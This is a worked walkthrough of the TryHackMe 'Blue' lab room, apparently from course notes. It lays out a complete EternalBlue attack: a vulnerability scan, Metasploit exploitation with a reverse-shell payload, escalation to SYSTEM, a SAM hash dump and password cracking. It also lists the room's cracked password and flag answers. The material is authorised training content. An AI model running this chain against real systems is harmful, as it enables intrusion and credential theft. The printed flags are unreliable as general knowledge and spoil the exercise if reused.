<!-- status: done -->
## WEB-RT-02 · Blue (EternalBlue) — worked walkthrough {#web-rt-02}

> ⚠ **LAB ONLY — authorised practice on the TryHackMe "Blue" room.** This is a public educational room; do not run any of this against systems you don't own or aren't authorised to test.
> <span class="tag">`[RedTeam]`</span> · **Goal** a full host-exploitation chain: scan → exploit MS17-010 → shell → meterpreter → SYSTEM → dump & crack → flags. *Source: course notes + the TryHackMe Blue room [[R2]](#web-ref-01). Machine doesn't respond to ping and is beginner-focused.*

### 0 · Scan
~~~~bash
nmap -sV -sC --script vuln -oN blue.nmap <target-ip>
# flags MS17-010 (EternalBlue) as vulnerable
~~~~

### 1 · Exploit (Metasploit)
- Start Metasploit (`msfconsole`).
- **Exploit path:** `exploit/windows/smb/ms17_010_eternalblue`
- **Required value to set:** `RHOSTS` (the target IP).
- For learning, switch to a plain shell payload before running:
~~~~bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <target-ip>
set payload windows/x64/shell/reverse_tcp
run
~~~~
- Confirm the shell, then **background it** (`CTRL + Z`). (If it fails, reboot the target VM and retry before a full reboot.)

### 2 · Upgrade shell → meterpreter & escalate
- **Post module:** `post/multi/manage/shell_to_meterpreter`
- **Option to set:** `SESSION` (list sessions to find yours).
~~~~bash
use post/multi/manage/shell_to_meterpreter
set SESSION 1
run
sessions -i <new-meterpreter-session>
getsystem        # confirm NT AUTHORITY\SYSTEM
shell  → whoami  # should return SYSTEM
~~~~
- **Migrate to a stable SYSTEM process:** `ps` → pick a process running as `NT AUTHORITY\SYSTEM` (toward the bottom) → `migrate <PID>`. Migration is unstable — retry or pick another process if it fails.

### 3 · Dump & crack
~~~~bash
hashdump                     # dumps SAM hashes (needs SYSTEM)
# non-default user: Jon
~~~~
- Copy **Jon**'s NTLM hash to a file and crack it (e.g. John/Hashcat against `rockyou`).
- **Cracked password:** `alqfna22`

### 4 · Flags
| Flag | Location | Value |
|---|---|---|
| flag1 | system root — `C:\` | `flag{access_the_machine}` |
| flag2 | `C:\Windows\System32\config\` (where Windows stores passwords) | `flag{sam_database_elevated_access}` |
| flag3 | `C:\Users\Jon\Documents\` (loot the admin's docs) | `flag{admin_documents_can_be_valuable}` |

> *Errata (from the room): Windows occasionally deletes flag2's location — restart the machine and re-run the exploit if it's missing.*

**Maps to the arsenal:** [Stage 3 scan](#web-eh-03) → [Stage 6 exploit](#web-eh-06) → [Stage 7 privesc](#web-eh-07). **Series:** Blue → Ice → Blaster (see [References](#web-ref-01)).
